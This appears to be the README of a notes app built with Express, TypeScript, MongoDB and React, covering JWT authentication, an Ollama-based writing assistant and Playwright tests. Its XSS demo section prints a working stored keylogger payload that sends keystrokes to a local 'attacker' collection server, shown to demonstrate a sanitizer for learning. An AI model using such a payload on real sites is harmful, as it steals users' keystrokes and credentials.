# Notes REST API Server

A full-stack notes app: a REST API built with **Express + TypeScript + MongoDB** and a **React + Vite** client.
Users sign up, log in with a JWT, and create, edit and delete their own notes. Notes support rich-text HTML, and an
AI assistant can help draft a note by searching existing notes.

The project also includes a small **XSS security demo**: a keylogger payload stored in a note, a local "attacker"
server that collects the keystrokes, and a client-side HTML sanitizer that blocks it.

## Features

- **Notes CRUD** with server-side pagination (newest first, up to 10 per page, total count in the `X-Total-Count` header)
- **User accounts**: passwords hashed with bcrypt, JWT bearer-token authentication
- **Ownership checks**: only a note's author can edit or delete it by id
- **Search**: case-insensitive substring search over note content
- **AI "Help me write"**: a tool-calling agent running on a local [Ollama](https://ollama.com) model, which can call a `filter_notes` tool to look up existing notes
- **Rich-text notes** with an allow-list HTML sanitizer (`b`, `strong`, `i`, `em`, `u`, `p`, `br`, `ul`, `ol`, `li`) that can be switched on and off in the UI
- **Request logging** to `backend/log.txt`
- **End-to-end tests** with Playwright

## Tech stack

| Layer    | Tools |
|----------|-------|
| Backend  | Node.js, Express 5, TypeScript, Mongoose, bcrypt, jsonwebtoken |
| Frontend | React 19, Vite, React Router, Axios |
| AI       | Ollama (default model `qwen2.5:3b`) |
| Testing  | Playwright |

## Project structure

```
.
├── backend/
│   ├── server.ts            # entry point (port 3001)
│   ├── expressApp.ts        # Express app and route mounting
│   ├── config/db.ts         # MongoDB connection
│   ├── routes/              # notes, users, login, ai
│   ├── controllers/         # request validation and responses
│   ├── services/            # business logic and DB access, AI agent
│   ├── models/              # Mongoose schemas: Note, User
│   └── middlewares/         # JWT authentication, request logger
├── frontend/
│   ├── src/
│   │   ├── components/      # HomePage, NotesList, NoteItem, CreateNote, Login, CreateUser, Pagination
│   │   ├── contexts/        # logged-in user, active page
│   │   ├── services/        # API clients
│   │   └── utils/           # pagination, sanitizeHtml
│   └── playwright-tests/    # end-to-end tests
└── attacker_server.js       # XSS demo: collects keystrokes into keylog.txt (port 4000)
```

## Getting started

### Prerequisites

- Node.js 20 or later
- A MongoDB database (local or MongoDB Atlas)
- [Ollama](https://ollama.com), only for the AI assistant: `ollama pull qwen2.5:3b`

### 1. Backend

```bash
cd backend
npm install
```

Create `backend/.env`:

```env
MONGODB_CONNECTION_URL=mongodb://127.0.0.1:27017/notes
SECRET=a-long-random-string-for-signing-jwts

# Optional (defaults shown)
OLLAMA_URL=http://127.0.0.1:11434
AI_MODEL=qwen2.5:3b
BACKEND_URL=http://127.0.0.1:3001
```

Run the server:

```bash
npm run dev
```

The API listens on `http://127.0.0.1:3001`.

### 2. Frontend

```bash
cd frontend
npm install
npm run dev
```

The app opens on `http://127.0.0.1:3000`.

## API

Protected routes need an `Authorization: Bearer <token>` header. You get the token from `POST /login`.

| Method | Path | Auth | Description |
|--------|------|------|-------------|
| `POST` | `/users` | No | Create a user. Body: `{ name, email, username, password }` → `201`, or `409` if the email or username is taken |
| `POST` | `/login` | No | Body: `{ username, password }` → `{ token, username, name, email }` |
| `GET` | `/notes?_page=1&_per_page=10` | No | Paginated notes, newest first. Total in the `X-Total-Count` header |
| `GET` | `/notes/:id` | No | Get a note by id |
| `GET` | `/notes/filter?query=text` | No | Up to 10 notes whose content contains `text` (case-insensitive) |
| `POST` | `/notes` | Yes | Create a note. Body: `{ title, content }`. The author is the logged-in user |
| `PUT` | `/notes/:id` | Yes (owner) | Update a note. Body: `{ title, content }` |
| `DELETE` | `/notes/:id` | Yes (owner) | Delete a note → `204` |
| `POST` | `/ai/complete` | Yes | Body: `{ prompt }` → `{ text }`. Returns `502` if Ollama is unreachable |

Example:

```bash
curl -X POST http://127.0.0.1:3001/login \
  -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"secret"}'

curl -X POST http://127.0.0.1:3001/notes \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer <token>" \
  -d '{"title":"Hello","content":"<b>My first note</b>"}'
```

## XSS demo

Note content is rendered as HTML, so a stored payload such as

```html
<img src=x onerror="document.addEventListener('keydown', e => fetch('http://127.0.0.1:4000/log', {method:'POST', body:e.key}))">
```

turns into a keylogger for anyone who views the note. To see it:

1. Start the attacker server: `cd backend && npm run attacker`. It writes keystrokes to `keylog.txt` in the project root.
2. Create a note with the payload above and switch the **Sanitizer** button to **OFF**. Keys you type now appear in `keylog.txt`.
3. Switch the sanitizer back **ON**. The `<img>` tag and its handler are removed and nothing is logged.

This is for learning, on your own machine only.

## Tests

The Playwright tests cover reading, creating, updating and deleting notes, the AI assistant, and the XSS demo with the
sanitizer on and off. Before running them, start the backend, MongoDB, Ollama and the attacker server.

```bash
cd frontend
npx playwright install chromium   # first run only
npm test
```

Playwright starts the frontend dev server on its own.
